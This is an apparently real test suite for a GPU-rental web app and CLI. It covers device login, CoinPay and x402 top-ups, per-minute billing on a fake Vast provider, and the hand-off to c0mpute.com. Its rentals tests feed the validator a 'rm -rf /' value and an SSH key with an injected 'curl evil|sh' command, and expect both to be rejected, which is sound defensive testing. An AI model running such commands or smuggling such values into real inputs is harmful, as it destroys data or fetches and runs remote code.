import { afterAll, afterEach, beforeEach, describe, expect, test } from 'bun:test';

/**
 * GPU renting moved to c0mpute.com: by default every rent surface hands off
 * there, new top-ups are closed, and live rentals are still billed and ended.
 * The legacy blocks below switch r4ck's own renting back on to keep the
 * billing paths covered.
 *
 * GPU rentals end to end over the Hono app and a real Postgres: device login
 * for the CLI, the prepaid balance (CoinPay checkout + signed webhook, x402
 * top-up), and rentals billed by the minute on a fake Vast, destroyed when the
 * balance runs out or refunded when they never boot.
 */
const url = process.env.DATABASE_URL;
if (!url) {
  test.skip('needs DATABASE_URL', () => {});
} else {
  const { migrate } = await import('@r4ck/db/migrate');
  const { sql } = await import('@r4ck/db');
  const { app } = await import('../apps/web/src/app.js');
  const auth = await import('@r4ck/auth');
  const accounts = await import('@r4ck/db/accounts');
  const billing = await import('@r4ck/db/billing');
  const gpus = await import('../apps/web/src/routes/gpus.js');
  const rentals = await import('../apps/web/src/lib/rentals.js');
  const { coinpayPlaceholderEmail } = await import('../apps/web/src/routes/auth.js');
  // CoinPay's signature: X-CoinPay-Signature: t=<unix>,v1=<hex HMAC-SHA256 of "t.rawBody">.
  const { createHmac } = await import('node:crypto');
  const signWebhook = (raw, secret) => {
    const t = Math.floor(Date.now() / 1000);
    return `t=${t},v1=${createHmac('sha256', secret).update(`${t}.${raw}`).digest('hex')}`;
  };
  const vastLib = await import('../apps/web/src/lib/vast.js');
  const handoff = await import('../apps/web/src/lib/c0mpute.js');
  const { config } = await import('@r4ck/config');
  await migrate();
  // Legacy blocks turn r4ck's own renting on; everything else sees the default (off).
  const renting = () => {
    beforeEach(() => {
      rentals.rentalSwitch.enabled = true;
    });
    afterEach(() => {
      rentals.rentalSwitch.enabled = false;
    });
  };

  const DOMAIN = 'gpus.test.r4ck';
  const path = (link) => link.replace(/^https?:\/\/[^/]+/, '');
  const sessionOf = (r) =>
    r.headers
      .getSetCookie()
      .find((c) => c.startsWith('r4k_session='))
      ?.split(';')[0];
  let seq = 0;
  async function signUp() {
    const email = `u${Date.now()}${seq++}@${DOMAIN}`;
    const link = await auth.createLoginLink(email, { next: '/gpus' });
    const r = await app.request(path(link), { headers: { accept: 'text/html' } });
    const user = await accounts.findOrCreateUser(email);
    return { session: sessionOf(r), user };
  }
  const json = (r) => r.json();
  const call = (p, { session, key, method = 'GET', body, headers = {} } = {}) =>
    app.request(p, {
      method,
      headers: {
        accept: 'application/json',
        ...(body ? { 'content-type': 'application/json' } : {}),
        ...(session ? { cookie: session } : {}),
        ...(key ? { authorization: `Bearer ${key}` } : {}),
        ...headers,
      },
      body: body ? JSON.stringify(body) : undefined,
    });
  const KEY =
    'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl test@r4ck';

  describe('device login', () => {
    test('code, approve in the browser, collect a working key once', async () => {
      const { session, user } = await signUp();
      const code = await json(
        await call('/api/v1/device/code', {
          method: 'POST',
          body: { client_name: 'r4ck CLI test' },
        }),
      );
      expect(code.user_code).toMatch(/^[A-Z]{4}-[A-Z]{4}$/);
      expect(code.verification_uri_complete).toContain(code.user_code);

      const pending = await call('/api/v1/device/token', {
        method: 'POST',
        body: { device_code: code.device_code },
      });
      expect(pending.status).toBe(400);
      expect((await json(pending)).error).toBe('authorization_pending');

      const page = await app.request(`/device?code=${code.user_code}`, {
        headers: { cookie: session, accept: 'text/html' },
      });
      expect(await page.text()).toContain('r4ck CLI test');
      const approve = await app.request('/device', {
        method: 'POST',
        headers: { cookie: session, 'content-type': 'application/x-www-form-urlencoded' },
        body: `user_code=${code.user_code}&action=approve`,
      });
      expect(approve.status).toBe(303);

      const done = await json(
        await call('/api/v1/device/token', {
          method: 'POST',
          body: { device_code: code.device_code },
        }),
      );
      expect(done.access_token).toMatch(/^r4k_/);
      const me = await json(await call('/api/v1/balance', { key: done.access_token }));
      expect(me.balance_usd).toBe(0);
      // Once only.
      const again = await call('/api/v1/device/token', {
        method: 'POST',
        body: { device_code: code.device_code },
      });
      expect((await json(again)).error).toBe('invalid_grant');
      expect(user.id).toBeTruthy();
    });

    test('denied stays denied; an unknown code is refused', async () => {
      const { session } = await signUp();
      const code = await json(await call('/api/v1/device/code', { method: 'POST', body: {} }));
      await app.request('/device', {
        method: 'POST',
        headers: { cookie: session, 'content-type': 'application/x-www-form-urlencoded' },
        body: `user_code=${code.user_code}&action=deny`,
      });
      expect(
        (
          await json(
            await call('/api/v1/device/token', {
              method: 'POST',
              body: { device_code: code.device_code },
            }),
          )
        ).error,
      ).toBe('access_denied');
      expect(
        (
          await json(
            await call('/api/v1/device/token', { method: 'POST', body: { device_code: 'nope' } }),
          )
        ).error,
      ).toBe('invalid_grant');
    });
  });

  test('CoinPay sign-in accounts get an address that can never receive mail', () => {
    expect(coinpayPlaceholderEmail('u_94ECa8/..x')).toBe('coinpay-u-94eca8---x@coinpay.invalid');
  });

  describe('balance top-ups (legacy, renting switched on)', () => {
    renting();
    test('x402: 402 offer, settle credits once per proof, daily cap holds', async () => {
      const { session, user } = await signUp();
      Object.assign(gpus.gpuOptions, {
        x402Key: 'x402_test',
        payTo: '0x000000000000000000000000000000000000dEaD',
      });
      let settles = 0;
      gpus.setSettle(async () => {
        settles++;
        return { ok: true, payer: '0xpayer', ref: 'tx', txHash: '0xabc', network: 'eip155:8453' };
      });
      const offer = await call('/api/v1/balance/topup?usd=5', { session });
      expect(offer.status).toBe(402);
      const o = await json(offer);
      expect(o.accepts[0].amount).toBe('5000000');
      expect(o.accepts[0].payTo).toBe(gpus.gpuOptions.payTo);

      const run = `0x${Date.now().toString(16)}${seq}`;
      const proof = (nonce) =>
        Buffer.from(
          JSON.stringify({
            x402Version: 2,
            scheme: 'exact',
            network: 'eip155:8453',
            payload: { authorization: { nonce, from: '0xpayer', value: '5000000' } },
          }),
        ).toString('base64');
      const paid = await call('/api/v1/balance/topup?usd=5', {
        session,
        headers: { 'x-payment': proof(run) },
      });
      expect(paid.status).toBe(200);
      expect((await json(paid)).balance_usd).toBe(5);
      // The same proof again credits nothing.
      const replay = await json(
        await call('/api/v1/balance/topup?usd=5', {
          session,
          headers: { 'x-payment': proof(run) },
        }),
      );
      expect(replay.credited).toBe(false);
      expect(replay.balance_usd).toBe(5);
      expect(settles).toBe(2);

      await billing.saveSettings(user.id, { max_topup_per_day_micros: 8_000_000 });
      const capped = await call('/api/v1/balance/topup?usd=5', { session });
      expect(capped.status).toBe(409);
      expect((await json(capped)).error).toContain('daily top-up cap');
    });

    test('checkout: the signed webhook credits the stored amount exactly once', async () => {
      const { session, user } = await signUp();
      Object.assign(gpus.gpuOptions, { checkout: true, webhookSecret: 'whsec_test' });
      let paid = false;
      const sid = `cs_test_${Date.now()}`;
      gpus.setCoinpay(() => ({
        createCheckoutSession: async (input) => ({
          id: sid,
          url: `/checkout/${sid}`,
          status: 'open',
          amount: input.amount,
          expiresAt: null,
        }),
        checkoutSession: async () => ({
          id: sid,
          status: paid ? 'paid' : 'open',
          paidAt: paid ? new Date().toISOString() : null,
          paidMethod: 'USDC_POL',
        }),
      }));
      const made = await json(
        await call('/api/v1/balance/checkout', {
          session,
          method: 'POST',
          body: { amount_usd: 12 },
        }),
      );
      expect(made.url).toContain(sid);

      const event = JSON.stringify({
        id: 'evt_1',
        type: 'payment.confirmed',
        data: { payment_id: 'p1', status: 'confirmed', amount_usd: 999, checkout_session_id: sid },
      });
      const bad = await app.request('/api/coinpay/webhook', {
        method: 'POST',
        headers: { 'x-coinpay-signature': 't=1,v1=00' },
        body: event,
      });
      expect(bad.status).toBe(401);

      paid = true;
      const send = () =>
        app.request('/api/coinpay/webhook', {
          method: 'POST',
          headers: { 'x-coinpay-signature': signWebhook(event, 'whsec_test') },
          body: event,
        });
      expect((await json(await send())).credited).toBe(true);
      expect((await json(await send())).credited).toBe(false);
      // 12, never the 999 the payload claims.
      expect(await billing.balanceMicros(user.id)).toBe(12_000_000);
    });
  });

  function fakeVast() {
    const state = { funds: 100, instances: new Map(), destroyed: [], next: 9000 };
    return Object.assign(state, {
      funds: async () => state.fundsValue ?? 100,
      offers: async ({ maxUsdPerHour }) =>
        [
          {
            offer_id: '111',
            gpu_name: 'RTX 4090',
            num_gpus: 1,
            gpu_ram_gb: 24,
            cpu_ram_gb: 64,
            location: 'US',
            cost_usd_per_hour: 0.3,
          },
          {
            offer_id: '222',
            gpu_name: 'RTX 3090',
            num_gpus: 1,
            gpu_ram_gb: 24,
            cpu_ram_gb: 32,
            location: 'CA',
            cost_usd_per_hour: 0.1,
          },
        ].filter((o) => o.cost_usd_per_hour <= maxUsdPerHour),
      create: async (_offerId, { onstart }) => {
        expect(onstart).toContain('ssh-ed25519');
        const id = String(state.next++);
        state.instances.set(id, {
          state: 'running',
          ssh_host: 'ssh5.vast.ai',
          ssh_port: 12345,
          public_ip: '1.2.3.4',
        });
        return id;
      },
      status: async (id) => state.instances.get(id) ?? { state: 'gone' },
      destroy: async (id) => {
        state.destroyed.push(id);
        state.instances.delete(id);
      },
    });
  }

  describe('rentals (legacy, renting switched on)', () => {
    renting();

    test('needs a prepaid hour, runs, bills by the minute, and is destroyed at zero', async () => {
      const v = fakeVast();
      v.fundsValue = 100;
      rentals.setVast(v);
      rentals.resetHouseCache();
      const { session, user } = await signUp();

      const offers = await json(await call('/api/v1/gpus/offers?max_usd_per_hour=1'));
      expect(offers.offers.map((o) => o.price_usd_per_hour)).toEqual([0.36, 0.12]);
      expect(offers.offers[0]._cost).toBeUndefined();

      const broke = await call('/api/v1/rentals', {
        session,
        method: 'POST',
        body: { offer_id: '222', gpu: 'RTX 3090', ssh_key: KEY },
      });
      expect(broke.status).toBe(402);

      await billing.post({
        userId: user.id,
        amountMicros: 1_000_000,
        kind: 'grant',
        ref: `grant:${user.id}`,
      });
      const bad = await call('/api/v1/rentals', {
        session,
        method: 'POST',
        body: { offer_id: '222', ssh_key: 'rm -rf /' },
      });
      expect(bad.status).toBe(400);
      const made = await call('/api/v1/rentals', {
        session,
        method: 'POST',
        body: { offer_id: '222', gpu: 'RTX 3090', ssh_key: KEY, image: 'pytorch' },
      });
      expect(made.status).toBe(201);
      const { rental } = await json(made);
      expect(rental.price_usd_per_hour).toBe(0.12);

      // Comes up.
      await rentals.tick(new Date());
      const up = await json(await call(`/api/v1/rentals/${rental.id}`, { session }));
      expect(up.rental.status).toBe('running');
      expect(up.rental.ssh).toBe('ssh -p 12345 root@ssh5.vast.ai');

      // Bill 5 hours from creation: $0.60, leaving $0.40.
      const row = await billing.getRental(rental.id);
      await rentals.tick(new Date(new Date(row.billed_until).getTime() + 5 * 3_600_000));
      expect(await billing.balanceMicros(user.id)).toBeGreaterThan(390_000);
      expect(await billing.balanceMicros(user.id)).toBeLessThan(410_000);

      // Another 5 hours: the balance goes negative, the box is destroyed.
      const row2 = await billing.getRental(rental.id);
      await rentals.tick(new Date(new Date(row2.billed_until).getTime() + 5 * 3_600_000));
      const ended = await billing.getRental(rental.id);
      expect(ended.status).toBe('ended');
      expect(ended.end_reason).toBe('balance ran out');
      expect(v.destroyed).toContain(ended.instance_id);
    });

    test('a box that never boots is destroyed and refunded; a stop ends it at once', async () => {
      const v = fakeVast();
      v.fundsValue = 100;
      rentals.setVast(v);
      rentals.resetHouseCache();
      const { session, user } = await signUp();
      await billing.post({
        userId: user.id,
        amountMicros: 5_000_000,
        kind: 'grant',
        ref: `grant:${user.id}`,
      });
      const { rental } = await json(
        await call('/api/v1/rentals', {
          session,
          method: 'POST',
          body: { offer_id: '111', gpu: 'RTX 4090', ssh_key: KEY },
        }),
      );
      const r = await billing.getRental(rental.id);
      v.instances.set(r.instance_id, { state: 'starting' });
      await rentals.tick(new Date(new Date(r.created_at).getTime() + 30 * 60_000));
      const failed = await billing.getRental(rental.id);
      expect(failed.status).toBe('failed');
      expect(await billing.balanceMicros(user.id)).toBe(5_000_000);

      const second = await json(
        await call('/api/v1/rentals', {
          session,
          method: 'POST',
          body: { offer_id: '222', gpu: 'RTX 3090', ssh_key: KEY },
        }),
      );
      const stopped = await json(
        await call(`/api/v1/rentals/${second.rental.id}`, { session, method: 'DELETE' }),
      );
      expect(stopped.rental.status).toBe('ended');
      expect(stopped.rental.end_reason).toBe('stopped by you');
    });

    test('the house guard refuses to rent on a low provider balance', async () => {
      const v = fakeVast();
      v.fundsValue = -4.37;
      rentals.setVast(v);
      rentals.resetHouseCache();
      const { session, user } = await signUp();
      await billing.post({
        userId: user.id,
        amountMicros: 5_000_000,
        kind: 'grant',
        ref: `grant:${user.id}`,
      });
      const r = await call('/api/v1/rentals', {
        session,
        method: 'POST',
        body: { offer_id: '222', gpu: 'RTX 3090', ssh_key: KEY },
      });
      expect(r.status).toBe(409);
      expect((await json(r)).error).toContain('provider credit is low');
    });

    test('ssh keys and Vast states', () => {
      expect(vastLib.validSshKey(KEY)).toBe(true);
      expect(vastLib.validSshKey(`${KEY}'; curl evil|sh '`)).toBe(false);
      expect(
        vastLib.instanceState({
          instances: {
            actual_status: 'running',
            intended_status: 'running',
            ssh_host: 'h',
            ssh_port: 2,
          },
        }).state,
      ).toBe('running');
      expect(
        vastLib.instanceState({
          instances: { actual_status: 'exited', intended_status: 'running' },
        }).state,
      ).toBe('failed');
      expect(vastLib.instanceState(null).state).toBe('gone');
    });
  });

  describe('CLI', () => {
    const cli = () => import('../apps/cli/src/index.js');
    const viaApp = (input, init) => {
      const u = new URL(typeof input === 'string' ? input : input.url);
      return app.request(u.pathname + u.search, init);
    };

    test('`r4ck login` gets a key through the device flow', async () => {
      const { deviceLogin, makeClient } = await cli();
      const { session } = await signUp();
      const out = [];
      const stderr = { write: (s) => out.push(s) };
      const pending = deviceLogin({
        client: makeClient({ api: 'http://r4ck.test', fetchImpl: viaApp }),
        stderr,
        sleep: 20,
      });
      // Approve it in the "browser" once the CLI has printed the code.
      for (let i = 0; i < 50 && !out.join('').match(/[A-Z]{4}-[A-Z]{4}/); i++)
        await new Promise((r) => setTimeout(r, 10));
      const code = out.join('').match(/[A-Z]{4}-[A-Z]{4}/)[0];
      await app.request('/device', {
        method: 'POST',
        headers: { cookie: session, 'content-type': 'application/x-www-form-urlencoded' },
        body: `user_code=${code}&action=approve`,
      });
      expect(await pending).toMatch(/^r4k_/);
    });

    test('payTopup (legacy autopay) pays over x402 with a real EIP-3009 signature', async () => {
      rentals.rentalSwitch.enabled = true;
      const { payTopup, makeClient } = await cli();
      const x402 = await import('@profullstack/x402-client');
      const { user } = await signUp();
      const key = (await auth.createApiKey({ userId: user.id, name: 'autopay test' })).key;
      Object.assign(gpus.gpuOptions, {
        x402Key: 'x402_test',
        payTo: '0x000000000000000000000000000000000000dEaD',
      });
      await billing.saveSettings(user.id, { max_topup_per_day_micros: 50_000_000 });
      const { wallet, privateKey } = x402.randomWallet();
      let seen = null;
      gpus.setSettle(async (payment, expected) => {
        seen = { payment, expected };
        return {
          ok: true,
          payer: payment.payload.authorization.from,
          ref: 'tx',
          txHash: '0xfeed',
          network: payment.network,
        };
      });
      process.env.X402_PRIVATE_KEY = privateKey;
      const r = await payTopup({
        client: makeClient({ api: 'http://r4ck.test', key, fetchImpl: viaApp }),
        usd: 3,
        flags: {},
        fetchImpl: viaApp,
        lib: x402,
      });
      expect(r.status).toBe(200);
      expect(r.body.balance_usd).toBe(3);
      expect(seen.payment.payload.authorization.from.toLowerCase()).toBe(
        wallet.address.toLowerCase(),
      );
      expect(seen.payment.payload.authorization.value).toBe('3000000');
      expect(seen.expected.payTo).toBe(gpus.gpuOptions.payTo);
      expect(seen.payment.payload.signature).toMatch(/^0x[0-9a-f]{130}$/i);
      delete process.env.X402_PRIVATE_KEY;
      rentals.rentalSwitch.enabled = false;
    });
  });

  test('pages render (legacy, renting switched on)', async () => {
    rentals.rentalSwitch.enabled = true;
    rentals.resetHouseCache();
    const anon = await app.request('/gpus', { headers: { accept: 'text/html' } });
    expect(anon.status).toBe(200);
    expect(await anon.text()).toContain('Rent a GPU');
    const { session } = await signUp();
    const mine = await app.request('/gpus', { headers: { accept: 'text/html', cookie: session } });
    const html = await mine.text();
    expect(html).toContain('Balance: $0.00');
    expect(html).toContain('Automatic top-up');
    rentals.rentalSwitch.enabled = false;
  });

  describe('c0mpute hand-off (the default)', () => {
    const anonJson = (p, body) =>
      app.request(p, {
        method: 'POST',
        headers: { accept: 'application/json', 'content-type': 'application/json' },
        body: JSON.stringify(body),
      });

    test('r4ck renting is off unless RENTALS_ENABLED says otherwise', () => {
      if (process.env.RENTALS_ENABLED === undefined) expect(config.rentals.enabled).toBe(false);
      expect(rentals.rentalSwitch.enabled).toBe(false);
    });

    test('POST /api/v1/rentals answers 410 with where to rent, no account needed', async () => {
      const r = await anonJson('/api/v1/rentals', { offer_id: '222', ssh_key: KEY });
      expect(r.status).toBe(410);
      const b = await json(r);
      expect(b.rent_at).toBe('https://c0mpute.com/rent/gpu');
      expect(b.api).toBe('https://c0mpute.com/api/v1/gpus/rentals');
      expect(b.rent_url).toBe('https://c0mpute.com/rent/gpu?offer=vast%3A222');
      expect(b.error).toContain('c0mpute.com');
      // An id that already names its provider passes through.
      const t = await json(await anonJson('/api/v1/rentals', { offer_id: 'thunder:h100_x1' }));
      expect(t.rent_url).toBe('https://c0mpute.com/rent/gpu?offer=thunder%3Ah100_x1');
      const none = await json(await anonJson('/api/v1/rentals', {}));
      expect(none.rent_url).toBe('https://c0mpute.com/rent/gpu');
    });

    test('the /gpus rent form redirects to c0mpute; a GET of it 301s there', async () => {
      const form = await app.request('/gpus/rent', {
        method: 'POST',
        headers: { 'content-type': 'application/x-www-form-urlencoded' },
        body: 'offer_id=111&ssh_key=x',
      });
      expect(form.status).toBe(303);
      expect(form.headers.get('location')).toBe('https://c0mpute.com/rent/gpu?offer=vast%3A111');
      const get = await app.request('/gpus/rent?offer=111');
      expect(get.status).toBe(301);
      expect(get.headers.get('location')).toBe('https://c0mpute.com/rent/gpu?offer=vast%3A111');
    });

    test('offers carry a c0mpute rent_url and the provider price', async () => {
      rentals.setVast(fakeVast());
      const r = await json(await call('/api/v1/gpus/offers?max_usd_per_hour=1'));
      expect(r.offers.map((o) => o.price_usd_per_hour)).toEqual([0.3, 0.1]);
      expect(r.offers[0].rent_url).toBe('https://c0mpute.com/rent/gpu?offer=vast%3A111');
      expect(r.margin).toBe(0);
      expect(r.rent_at).toBe('https://c0mpute.com/rent/gpu');
    });

    test('new top-ups are closed; the balance stays readable', async () => {
      const { session, user } = await signUp();
      Object.assign(gpus.gpuOptions, {
        checkout: true,
        x402Key: 'x402_test',
        payTo: '0x000000000000000000000000000000000000dEaD',
      });
      const x402 = await call('/api/v1/balance/topup?usd=5', { session });
      expect(x402.status).toBe(410);
      expect((await json(x402)).rent_at).toBe('https://c0mpute.com/rent/gpu');
      const co = await call('/api/v1/balance/checkout', {
        session,
        method: 'POST',
        body: { amount_usd: 5 },
      });
      expect(co.status).toBe(410);
      await billing.post({
        userId: user.id,
        amountMicros: 2_500_000,
        kind: 'grant',
        ref: `grant:${user.id}`,
      });
      const bal = await json(await call('/api/v1/balance', { session }));
      expect(bal.balance_usd).toBe(2.5);
      expect(bal.ledger.length).toBe(1);
    });

    test('a rental still live after the switch is billed, ended at zero, and stoppable', async () => {
      const v = fakeVast();
      rentals.setVast(v);
      rentals.resetHouseCache();
      const { session, user } = await signUp();
      await billing.post({
        userId: user.id,
        amountMicros: 1_000_000,
        kind: 'grant',
        ref: `grant:${user.id}`,
      });
      // Made while renting was on...
      rentals.rentalSwitch.enabled = true;
      const { rental } = await json(
        await call('/api/v1/rentals', {
          session,
          method: 'POST',
          body: { offer_id: '222', gpu: 'RTX 3090', ssh_key: KEY },
        }),
      );
      const second = await json(
        await call('/api/v1/rentals', {
          session,
          method: 'POST',
          body: { offer_id: '111', gpu: 'RTX 4090', ssh_key: KEY },
        }),
      );
      rentals.rentalSwitch.enabled = false;
      // ...and still billed, stoppable and ended after it.
      await rentals.tick(new Date());
      const stopped = await json(
        await call(`/api/v1/rentals/${second.rental.id}`, { session, method: 'DELETE' }),
      );
      expect(stopped.rental.status).toBe('ended');
      const row = await billing.getRental(rental.id);
      await rentals.tick(new Date(new Date(row.billed_until).getTime() + 10 * 3_600_000));
      const ended = await billing.getRental(rental.id);
      expect(ended.status).toBe('ended');
      expect(ended.end_reason).toBe('balance ran out');
      expect(v.destroyed).toContain(ended.instance_id);
      const listed = await json(await call('/api/v1/rentals', { session }));
      expect(listed.rentals.length).toBe(2);
    });

    test('/gpus hands off: Rent buttons open c0mpute, no top-up forms', async () => {
      rentals.setVast(fakeVast());
      const anon = await (await app.request('/gpus', { headers: { accept: 'text/html' } })).text();
      expect(anon).toContain('GPU renting is on c0mpute.com');
      expect(anon).toContain('https://c0mpute.com/rent/gpu?offer=vast%3A111');
      expect(anon).not.toContain('Automatic top-up');
      expect(anon).not.toContain('action="/gpus/rent"');
      const fresh = await signUp();
      const empty = await (
        await app.request('/gpus', { headers: { accept: 'text/html', cookie: fresh.session } })
      ).text();
      expect(empty).not.toContain('Your r4ck balance');
      await billing.post({
        userId: fresh.user.id,
        amountMicros: 1_250_000,
        kind: 'grant',
        ref: `grant:${fresh.user.id}`,
      });
      const mine = await (
        await app.request('/gpus', { headers: { accept: 'text/html', cookie: fresh.session } })
      ).text();
      expect(mine).toContain('Your r4ck balance: $1.25');
      expect(mine).toContain('Your rentals');
      expect(mine).not.toContain('Add funds with CoinPay');
    });

    test('search rows link Vast.ai and Thunder Compute GPUs to c0mpute', () => {
      expect(
        handoff.rentUrlForServer({
          provider: 'thunder-compute',
          external_id: 'thunder-compute:plan:h100_x1',
        }),
      ).toBe('https://c0mpute.com/rent/gpu?offer=thunder%3Ah100_x1');
      expect(
        handoff.rentUrlForServer({
          provider: 'vast-ai',
          external_id: 'vast-ai:plan:rtx-5080-x4-jp',
        }),
      ).toBe('https://c0mpute.com/rent/gpu');
      expect(
        handoff.rentUrlForServer({ provider: 'hetzner', external_id: 'hetzner:plan:cx22' }),
      ).toBeNull();
      expect(handoff.rentUrl('not an id')).toBe('https://c0mpute.com/rent/gpu');
    });

    test('`r4ck rent` prints the c0mpute link, curl and MCP call, and exits 0', async () => {
      const { run } = await import('../apps/cli/src/index.js');
      let out = '';
      const stdout = {
        write: (s) => {
          out += s;
        },
      };
      const noServer = () => {
        throw new Error('rent must not call the server');
      };
      const code = await run(['rent', '123456', '--api', 'http://r4ck.test'], {
        stdout,
        stderr: stdout,
        fetchImpl: noServer,
      });
      expect(code ?? 0).toBe(0);
      expect(out).toContain('https://c0mpute.com/rent/gpu?offer=vast%3A123456');
      expect(out).toContain('curl -s https://c0mpute.com/api/v1/gpus/rentals');
      expect(out).toContain('rent_gpu');
      out = '';
      await run(['rent', '--json', '--api', 'http://r4ck.test'], {
        stdout,
        stderr: stdout,
        fetchImpl: noServer,
      });
      const j = JSON.parse(out);
      expect(j.rent_at).toBe('https://c0mpute.com/rent/gpu');
      expect(j.mcp.tool).toBe('rent_gpu');
      out = '';
      await run(['topup', '10', '--api', 'http://r4ck.test'], {
        stdout,
        stderr: stdout,
        fetchImpl: noServer,
      });
      expect(out).toContain('c0mpute.com');
    });
  });

  afterAll(async () => {
    await sql`delete from users where email::text like ${`%@${DOMAIN}`}`;
  });
}
